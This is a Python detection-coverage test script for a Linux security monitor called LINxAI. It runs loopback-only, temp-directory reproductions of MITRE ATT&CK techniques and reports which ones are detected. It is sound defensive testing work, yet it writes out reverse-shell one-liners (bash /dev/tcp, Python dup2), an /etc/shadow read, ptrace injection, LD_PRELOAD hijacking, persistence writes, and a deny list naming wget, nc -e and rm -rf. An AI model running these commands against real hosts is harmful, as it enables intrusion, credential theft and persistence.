"""Measured attack coverage of the LINxAI detection (12 Dec 2026).

A table of Linux MITRE ATT&CK techniques, each with a HARMLESS local reproduction written for this
project (the ideas follow the public Atomic Red Team test catalogue; nothing of that suite is
downloaded, vendored or fetched, and this script never touches the network beyond loopback), the
LINxAI rule expected to fire, and whether it needs root. On a lab machine, as the ORDINARY user,
with the sensor and the monitor running:

    LINXAI_TEST_COVERAGE=1 python3 -B scripts/lab/attack_coverage.py --out-dir runs/coverage

it runs every technique that does not need root, reads the incident timeline of the monitor
(~/.linxai/security.sqlite), and writes attack-coverage.json and attack-coverage.md:

    detected        an incident attributable to the run (same process tree, same temporary
                    directory or same loopback port) was raised
    missed          nothing was raised: a real gap, listed as such (several are predicted)
    not applicable  needs root (documented, never run by this script), a tool the host lacks,
                    or cannot be reproduced harmlessly on loopback

The coverage figure is detected / (detected + missed) over the techniques that were actually
run, with the counts beside it. Nothing is estimated: a technique not run is "not applicable",
not a pass. The `expected` column is a prediction made from the rules; the report says whether
the measurement agreed, so a wrong prediction is visible too.

Harmlessness: every file is created under one temporary directory below /tmp (removed
afterwards, also on failure); HOME is pointed into it; connections are to 127.0.0.1 listeners
the script opens itself; no credential is read as root (the /etc/shadow read is refused by
permissions: the attempt is what is observed); nothing is installed or enabled. One technique
(user crontab) briefly installs a comment-only entry and restores the previous crontab in a
trap; pass --skip-state to leave it out. `--list` prints the table and runs nothing.
"""
import argparse
import json
import os
from pathlib import Path
import platform
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

ROOT = Path(__file__).resolve().parent.parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

# Placeholders in a reproduction: {tmp} this technique's temporary directory, {home} a fake home
# inside it, {port} a loopback listener that accepts and closes, {c2port} a listener on 4444.
PY_REVERSE = ("import socket,os;s=socket.create_connection(('127.0.0.1',{port}),3);"
              "[os.dup2(s.fileno(),f) for f in (0,1,2)];os.execv('/bin/sh',['sh','-c','sleep 3'])")
PY_PTRACE = ("import ctypes,subprocess,os;l=ctypes.CDLL(None,use_errno=True);c=subprocess.Popen(['sleep','2']);"
             "r=l.ptrace(16,c.pid,0,0);os.waitpid(c.pid,0) if r==0 else None;l.ptrace(17,c.pid,0,0);c.kill();c.wait()")
CRON = ("crontab -l > {tmp}/crontab.orig 2>/dev/null; had=$?; "
        "restore() {{ if [ $had -eq 0 ]; then crontab {tmp}/crontab.orig; else crontab -r 2>/dev/null; fi; }}; "
        "trap restore EXIT INT TERM; printf '# linxai coverage\\n' > {tmp}/crontab.new; crontab {tmp}/crontab.new")

# id, technique, name, tactic, reproduction, expected rules (empty = predicted miss), needs_root, requires, note
TECHNIQUES = [
    # ── predicted detections ────────────────────────────────────────────────
    dict(id="AC-01", technique="T1003.008", name="OS credential dumping: /etc/passwd and /etc/shadow", tactic="credential-access",
         run="cat /etc/shadow > /dev/null 2>&1; true", expected=("sensitive_file_attempt",),
         note="the read is refused by file permissions; the attempt is what is observed"),
    dict(id="AC-02", technique="T1003.008", name="Same, relative name after cd (bypass BP-001)", tactic="credential-access",
         run="cd /etc && cat shadow > /dev/null 2>&1; true", expected=("sensitive_file_attempt",)),
    dict(id="AC-03", technique="T1003.008", name="Same, through a symlink (bypass BP-005)", tactic="credential-access",
         run="ln -s /etc/shadow {tmp}/lnk && cat {tmp}/lnk > /dev/null 2>&1; true", expected=("sensitive_file_attempt",),
         note="expected only with the kernel inode/file_open probes; a miss before the LSM redeploy is the known gap"),
    dict(id="AC-04", technique="T1059.004", name="Unix shell: bash /dev/tcp reverse shell", tactic="execution",
         run="bash -c 'exec 3<>/dev/tcp/127.0.0.1/{port}; echo cov >&3; exec 3>&-'", expected=("shell_network_connection",)),
    dict(id="AC-05", technique="T1059.006", name="Python reverse shell (socket dup2'd onto a shell)", tactic="execution",
         run='python3 -c "' + PY_REVERSE + '"', expected=("remote_shell_socket_stdio",)),
    dict(id="AC-06", technique="T1204.002", name="User execution: payload run from /tmp by absolute path", tactic="execution",
         run="cp /usr/bin/true {tmp}/payload && {tmp}/payload", expected=("temporary_executable_attempt",)),
    dict(id="AC-07", technique="T1204.002", name="Same, as ./payload after cd (bypass BP-002)", tactic="execution",
         run="cp /usr/bin/true {tmp}/payload2 && cd {tmp} && ./payload2", expected=("temporary_executable_attempt",)),
    dict(id="AC-08", technique="T1140", name="Deobfuscate/decode files: base64 payload decoded and run", tactic="defense-evasion",
         run="base64 /usr/bin/true | base64 -d > {tmp}/dec && chmod 700 {tmp}/dec && {tmp}/dec", expected=("temporary_executable_attempt",),
         requires=("base64",)),
    dict(id="AC-09", technique="T1036.003", name="Masquerading: bash copied as 'kworker-cov' opens a socket", tactic="defense-evasion",
         run="cp /bin/bash {tmp}/kworker-cov && {tmp}/kworker-cov -c 'exec 3<>/dev/tcp/127.0.0.1/{port}; sleep 3; exec 3>&-'",
         expected=("masqueraded_tool_execution", "shell_network_connection", "temporary_executable_attempt")),
    dict(id="AC-10", technique="T1046", name="Network service discovery: a scanner named nmap runs", tactic="discovery",
         run="printf '#!/bin/sh\\nexit 0\\n' > {tmp}/nmap && chmod 700 {tmp}/nmap && {tmp}/nmap",
         expected=("attack_tool_execution", "temporary_executable_attempt"), note="a do-nothing script named nmap"),
    dict(id="AC-11", technique="T1571", name="Non-standard port: connection to a classic backdoor port (4444)", tactic="command-and-control",
         run='python3 -c "import socket;s=socket.create_connection((\'127.0.0.1\',{c2port}),3);s.close()"', expected=("unusual_connection_attempt",)),
    dict(id="AC-12", technique="T1098.004", name="SSH authorized_keys opened for append (no bytes written)", tactic="persistence",
         run="mkdir -p {home}/.ssh && : >> {home}/.ssh/authorized_keys", expected=("persistence_write_attempt",)),
    dict(id="AC-13", technique="T1546.004", name="Unix shell configuration: ~/.bashrc appended (written by sh)", tactic="persistence",
         run="mkdir -p {home} && echo '# linxai coverage' >> {home}/.bashrc", expected=("persistence_write_attempt",),
         note="the writer is sh, a process the root sensor used to filter out (bypass BP-010)"),
    dict(id="AC-14", technique="T1543.002", name="Systemd service: a user unit file is written (never enabled)", tactic="persistence",
         run="mkdir -p {home}/.config/systemd/user && printf '[Unit]\\nDescription=linxai coverage\\n' > {home}/.config/systemd/user/linxai-cov.service",
         expected=("persistence_write_attempt",)),
    dict(id="AC-15", technique="T1547.013", name="XDG autostart entry written (never logged in)", tactic="persistence",
         run="mkdir -p {home}/.config/autostart && printf '[Desktop Entry]\\nType=Application\\nName=cov\\nExec=/bin/true\\n' > {home}/.config/autostart/linxai-cov.desktop",
         expected=("persistence_write_attempt",)),
    dict(id="AC-16", technique="T1053.003", name="Cron: a user crontab is installed (comment only) and restored", tactic="persistence",
         run=CRON, expected=("persistence_write_attempt",), requires=("crontab",), state=True,
         note="prediction from the rules, never measured; the crontab helper writes under /var/spool/cron as the user"),
    # ── predicted misses (real gaps the report must show) ────────────────────
    dict(id="AC-20", technique="T1055.008", name="Process injection: ptrace attach to an own child", tactic="defense-evasion",
         run='python3 -c "' + PY_PTRACE + '"', expected=(), note="no ptrace hook exists"),
    dict(id="AC-21", technique="T1574.006", name="Dynamic linker hijacking: LD_PRELOAD of a copied library", tactic="persistence",
         run="L=$(ls /lib/x86_64-linux-gnu/libm.so.6 /usr/lib/*/libm.so.6 2>/dev/null | head -1); cp \"$L\" {tmp}/libpre.so && LD_PRELOAD={tmp}/libpre.so /bin/true",
         expected=(), note="exec records carry no environment; the library file is an ordinary open"),
    dict(id="AC-22", technique="T1548.001", name="Setuid and setgid: chmod u+s on a copy of true", tactic="privilege-escalation",
         run="cp /usr/bin/true {tmp}/suid && chmod u+s {tmp}/suid", expected=(), note="no chmod/setuid hook"),
    dict(id="AC-23", technique="T1222.002", name="File permissions modification: chmod 777", tactic="defense-evasion",
         run=": > {tmp}/perm && chmod 777 {tmp}/perm", expected=()),
    dict(id="AC-24", technique="T1070.004", name="Indicator removal: file deletion", tactic="defense-evasion",
         run=": > {tmp}/victim.log && rm {tmp}/victim.log", expected=(), note="no unlink hook"),
    dict(id="AC-25", technique="T1070.006", name="Timestomp: touch -d on a file", tactic="defense-evasion",
         run=": > {tmp}/stamp && touch -d '2001-01-01 00:00:00' {tmp}/stamp", expected=()),
    dict(id="AC-26", technique="T1564.001", name="Hidden files: a dot file is created", tactic="defense-evasion",
         run=": > {tmp}/.hidden-cov", expected=()),
    dict(id="AC-27", technique="T1552.004", name="Private keys: a (fake, empty) id_rsa is read", tactic="credential-access",
         run="mkdir -p {home}/.ssh && : > {home}/.ssh/id_rsa && cat {home}/.ssh/id_rsa > /dev/null",
         expected=(), note="the kernel probe flags id_rsa; no rule in security/events.py uses it"),
    dict(id="AC-28", technique="T1003.007", name="Proc filesystem: /proc/<pid>/mem opened (own process)", tactic="credential-access",
         run='python3 -c "import os;open(\'/proc/%d/mem\'%os.getpid(),\'rb\').close()"', expected=(),
         note="/proc is excluded by the kernel filter except root/cwd links"),
    dict(id="AC-29", technique="T1087.001", name="Account discovery: /etc/passwd read", tactic="discovery",
         run="cat /etc/passwd > /dev/null", expected=(), note="by design: not a watched file (every login reads it)"),
    dict(id="AC-30", technique="T1082", name="System information discovery: uname, /proc/version", tactic="discovery",
         run="uname -a > /dev/null; cat /proc/version > /dev/null", expected=(), note="no discovery rules by design"),
    dict(id="AC-31", technique="T1057", name="Process discovery: ps", tactic="discovery",
         run="ps aux > /dev/null 2>&1; true", expected=(), note="no discovery rules by design"),
    dict(id="AC-32", technique="T1016", name="Network configuration discovery: ip, ss", tactic="discovery",
         run="ip addr > /dev/null 2>&1; ss -tn > /dev/null 2>&1; true", expected=(), note="no discovery rules by design"),
    dict(id="AC-33", technique="T1105", name="Ingress tool transfer: curl from a loopback server", tactic="command-and-control",
         run="curl -s -m 2 http://127.0.0.1:{port}/payload -o {tmp}/payload.bin; true", expected=(), requires=("curl",),
         note="curl to an ordinary port; no rule on benign tools"),
    dict(id="AC-34", technique="T1560.001", name="Archive collected data: tar czf", tactic="collection",
         run="cd {tmp} && : > a && tar czf a.tgz a", expected=(), requires=("tar",)),
    # ── not applicable here: documented, never run by this script ────────────
    dict(id="AC-40", technique="T1547.006", name="Kernel modules and extensions: insmod/modprobe", tactic="persistence",
         run="(not run) insmod ./empty.ko", expected=(), needs_root=True, note="needs root; no module-load hook; predicted miss"),
    dict(id="AC-41", technique="T1136.001", name="Create local account: useradd", tactic="persistence",
         run="(not run) useradd linxai-cov", expected=(), needs_root=True, note="needs root; predicted miss"),
    dict(id="AC-42", technique="T1543.002", name="Systemd service as root: unit in /etc/systemd/system", tactic="persistence",
         run="(not run) printf ... > /etc/systemd/system/cov.service", expected=(), needs_root=True,
         note="root's persistence rule covers only ld.so.preload and authorized_keys; predicted miss"),
    dict(id="AC-43", technique="T1053.003", name="Cron as root: file in /etc/cron.d", tactic="persistence",
         run="(not run) printf ... > /etc/cron.d/cov", expected=(), needs_root=True, note="same limit as AC-42; predicted miss"),
    dict(id="AC-44", technique="T1574.006", name="LD_PRELOAD system-wide: /etc/ld.so.preload as root", tactic="persistence",
         run="(not run) echo /lib/x.so >> /etc/ld.so.preload", expected=("persistence_write_attempt",), needs_root=True,
         note="needs root; predicted detected (a root rule exists)"),
    dict(id="AC-45", technique="T1548.003", name="Sudo: a file in /etc/sudoers.d as root", tactic="privilege-escalation",
         run="(not run) visudo -f /etc/sudoers.d/cov", expected=(), needs_root=True, note="sensitive_file_attempt excludes root; predicted miss"),
    dict(id="AC-46", technique="T1070.002", name="Clear Linux or Mac system logs: truncate /var/log", tactic="defense-evasion",
         run="(not run) truncate -s 0 /var/log/cov.log", expected=(), needs_root=True, note="needs root; predicted miss"),
    dict(id="AC-47", technique="T1055.008", name="ptrace into another user's process (CAP_SYS_PTRACE)", tactic="defense-evasion",
         run="(not run) ptrace attach to a process of another account", expected=(), needs_root=True, note="needs root; predicted miss"),
    dict(id="AC-48", technique="T1562.001", name="Impair defenses: stop the sensor or the monitor", tactic="defense-evasion",
         run="(not run) systemctl stop linxai-sensor", expected=(), needs_root=True,
         note="would disable the system under test; never run here"),
    dict(id="AC-49", technique="T1048.003", name="Exfiltration over an unencrypted protocol to a routable address", tactic="exfiltration",
         run="(not run) needs a destination outside loopback and private ranges", expected=("possible_data_exfiltration",),
         unreproducible="possible_data_exfiltration only fires for a public destination; loopback cannot reproduce it harmlessly"),
]
FIELDS = {"id", "technique", "name", "tactic", "run", "expected", "needs_root", "requires", "state", "note", "unreproducible",
          "rule", "runtime_dir"}
DEFAULTS = {"needs_root": False, "requires": (), "state": False, "note": "", "unreproducible": "", "rule": "", "runtime_dir": False}
# One row per adapted public rule (security/rules), kept as data beside this script (13 Dec 2026).
RULE_COVERAGE = Path(__file__).resolve().parent / "rule_coverage.json"
ID_FORMAT = re.compile(r"^T\d{4}(\.\d{3})?$")
FORBIDDEN_IN_RUN = ("sudo", "su -", "wget", "dd if=", "mkfs", "nc -e", "rm -rf", "https://", "ftp://")


def specs():
    return [{**DEFAULTS, **item} for item in TECHNIQUES]


def rule_specs():
    """Rows for the adapted public rules, from rule_coverage.json. `expected` and `requires` are lists
    there and become tuples here; `{rt}` in a reproduction is the user's runtime directory (a tmpfs
    outside /tmp, where a program started from /tmp would be taken by the earlier temp-directory rule)."""
    rows = json.loads(RULE_COVERAGE.read_text(encoding="utf-8"))["rows"]
    return [{**DEFAULTS, **row, "expected": tuple(row.get("expected", ())), "requires": tuple(row.get("requires", ()))} for row in rows]


def all_specs():
    return specs() + rule_specs()


# ── attribution and classification (pure; tested offline) ───────────────────

def attributed(incident, pids, marker, ports, started):
    """Is this incident the consequence of this run? Same process tree, or the run's own
    temporary directory in the path, or its loopback port."""
    evidence = incident.get("evidence") or {}
    target = evidence.get("target") or {}
    chain = [hop.get("pid") for hop in (incident.get("lineage") or {}).get("chain", []) if isinstance(hop, dict)]
    if evidence.get("pid") in pids or any(pid in pids for pid in chain):
        return True
    if marker and any(marker in str(target.get(key, "")) for key in ("path", "typed")):
        return True
    return target.get("port") in ports and incident.get("created", 0) >= started


def classify(spec, rules, ran, reason=""):
    """One result row. `rules` are the rules of the attributed incidents."""
    row = {"id": spec["id"], "technique": spec["technique"], "name": spec["name"], "tactic": spec["tactic"],
           "reproduction": spec["run"], "expected": list(spec["expected"]) or ["(none: predicted miss)"],
           "needs_root": spec["needs_root"], "note": spec["note"]}
    if not ran:
        row.update(status="not_applicable", reason=reason, observed=[], prediction="not measured")
        return row
    rules = sorted(set(rules))
    expected = set(spec["expected"])
    row["observed"] = rules
    row["status"] = "detected" if rules else "missed"
    if expected:
        row["prediction"] = "agreed" if expected & set(rules) else "disagreed (expected detection)"
    else:
        row["prediction"] = "disagreed (detected, predicted miss)" if rules else "agreed"
    return row


def summarize(rows):
    count = {key: sum(row["status"] == key for row in rows) for key in ("detected", "missed", "not_applicable")}
    measured = count["detected"] + count["missed"]
    return {**count, "measured": measured, "total": len(rows),
            "coverage": f"{count['detected']} of {measured} measured techniques detected" if measured else "nothing measured",
            "prediction_disagreed": [row["id"] for row in rows if row["prediction"].startswith("disagreed")]}


def markdown(report):
    summary, rows = report["summary"], report["techniques"]
    lines = ["# LINxAI attack coverage", "",
             f"Generated {report['generated']} on {report['platform']} (kernel {report['kernel']}), uid {report['uid']}. "
             "Whether the sensor ran the kernel-path (LSM) probes is in `linxai --status` and the sensor journal; "
             "record it beside this report.", "",
             f"**{summary['coverage']}.** {summary['missed']} missed, {summary['not_applicable']} not applicable "
             f"(needs root, tool missing or not reproducible harmlessly), {summary['total']} techniques in the table. "
             "Each reproduction is local and harmless; coverage counts only techniques that were run.", ""]
    for status, title in (("detected", "Detected"), ("missed", "Missed (gaps)"), ("not_applicable", "Not applicable")):
        chosen = [row for row in rows if row["status"] == status]
        lines += [f"## {title} ({len(chosen)})", ""]
        if not chosen:
            lines += ["None.", ""]
            continue
        lines += ["| Id | ATT&CK | Technique | Expected rule | Observed | Prediction | Note |", "|---|---|---|---|---|---|---|"]
        for row in chosen:
            note = (row.get("reason") or row["note"]).replace("|", "/")
            lines.append(f"| {row['id']} | {row['technique']} | {row['name']} | {', '.join(row['expected'])} | "
                         f"{', '.join(row['observed']) or '-'} | {row['prediction']} | {note} |")
        lines.append("")
    if summary["prediction_disagreed"]:
        lines += ["## Predictions the measurement did not confirm", "", ", ".join(summary["prediction_disagreed"]), ""]
    return "\n".join(lines)


# ── the run ──────────────────────────────────────────────────────────────────

def listen(port=0):
    server = socket.socket()
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind(("127.0.0.1", port))
    except OSError:
        server.close()
        return None, port                     # something already listens there: any listener is a valid target
    server.listen(16)

    def serve():
        while True:
            try:
                conn, _ = server.accept()
            except OSError:
                return
            conn.close()
    threading.Thread(target=serve, daemon=True).start()
    return server, server.getsockname()[1]


def run_one(spec, store, args, ports, incidents_since):
    work = tempfile.mkdtemp(prefix="cov-", dir="/tmp")
    home = os.path.join(work, "home")
    os.makedirs(home)
    started = time.time()
    script = spec["run"].format(tmp=work, home=home, port=ports["port"], c2port=ports["c2port"],
                                rt=os.environ.get("XDG_RUNTIME_DIR", ""))
    env = {**os.environ, "HOME": home, "PATH": "/usr/local/bin:/usr/bin:/bin"}
    try:
        child = subprocess.Popen(["/bin/sh", "-c", script], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL, cwd="/", env=env, start_new_session=True)
        try:
            child.wait(20)
        except subprocess.TimeoutExpired:
            child.kill(); child.wait()
        deadline, found = time.monotonic() + (args.wait if spec["expected"] else args.grace), []
        while time.monotonic() < deadline:
            found = [r for r in incidents_since(store, started, slack=0)
                     if attributed(r, {child.pid}, os.path.basename(work), {ports["port"], ports["c2port"]}, started)]
            if spec["expected"] and any(r["rule"] in spec["expected"] for r in found):
                break
            time.sleep(0.5)
        return [r["rule"] for r in found], round(min((r["created"] for r in found), default=started) - started, 2) if found else None
    finally:
        shutil.rmtree(work, ignore_errors=True)


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--state", default=str(Path.home() / ".linxai"))
    parser.add_argument("--out-dir", default=".")
    parser.add_argument("--wait", type=float, default=10.0, help="seconds to wait for an expected incident")
    parser.add_argument("--grace", type=float, default=4.0, help="seconds to wait before calling a predicted miss a miss")
    parser.add_argument("--skip-state", action="store_true", help="leave out the technique that briefly edits the user crontab")
    parser.add_argument("--only", action="append", help="run only this id (repeatable)")
    parser.add_argument("--list", action="store_true", help="print the table and run nothing")
    args = parser.parse_args(argv)
    table = all_specs()
    if args.list:
        for item in table:
            print(f"{item['id']} {item['technique']:10} {'root ' if item['needs_root'] else 'user '}"
                  f"{','.join(item['expected']) or '(miss)':34} {item['name']}")
        return 0
    if os.environ.get("LINXAI_TEST_COVERAGE") != "1":
        print("PENDING: opt in with LINXAI_TEST_COVERAGE=1 on the prepared isolated Linux lab machine"); return 3
    if not sys.platform.startswith("linux") or os.getuid() == 0:
        print("FAIL: run on Linux as the ordinary user (root-only techniques are documented, never run)"); return 2
    store = Path(args.state) / "security.sqlite"
    if not store.exists():
        print("FAIL: no monitor store; start the sensor and the monitor first"); return 2
    from scripts.accept_detection import incidents_since
    server, port = listen()
    c2, c2port = listen(4444)
    ports = {"port": port, "c2port": c2port}
    rows = []
    for spec in table:
        if args.only and spec["id"] not in args.only:
            continue
        missing = [tool for tool in spec["requires"] if not shutil.which(tool)]
        if spec["needs_root"]:
            row = classify(spec, [], False, "needs root; documented, never run by this script")
        elif spec["unreproducible"]:
            row = classify(spec, [], False, spec["unreproducible"])
        elif missing:
            row = classify(spec, [], False, "tool not installed: " + ", ".join(missing))
        elif spec["runtime_dir"] and not os.path.isdir(os.environ.get("XDG_RUNTIME_DIR", "")):
            row = classify(spec, [], False, "no XDG_RUNTIME_DIR: the stand-in program must run outside /tmp")
        elif spec["state"] and args.skip_state:
            row = classify(spec, [], False, "skipped (--skip-state): it edits the user crontab")
        else:
            rules, latency = run_one(spec, store, args, ports, incidents_since)
            row = classify(spec, rules, True)
            row["latency_s"] = latency
        rows.append(row)
        print(f"{row['status']:15} {row['id']} {row['technique']:10} {row['name'][:58]:58} {row['observed']}", flush=True)
        time.sleep(1.0)                                       # keep techniques apart in time
    for item in (server, c2):
        if item:
            item.close()
    report = {"generated": time.strftime("%Y-%m-%d %H:%M:%S"), "platform": platform.system(), "kernel": platform.release(),
              "uid": os.getuid(), "summary": summarize(rows), "techniques": rows}
    out = Path(args.out_dir)
    out.mkdir(parents=True, exist_ok=True)
    (out / "attack-coverage.json").write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    (out / "attack-coverage.md").write_text(markdown(report) + "\n", encoding="utf-8")
    print(report["summary"]["coverage"], "|", {k: report["summary"][k] for k in ("detected", "missed", "not_applicable")})
    print(f"written: {out / 'attack-coverage.json'} and {out / 'attack-coverage.md'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
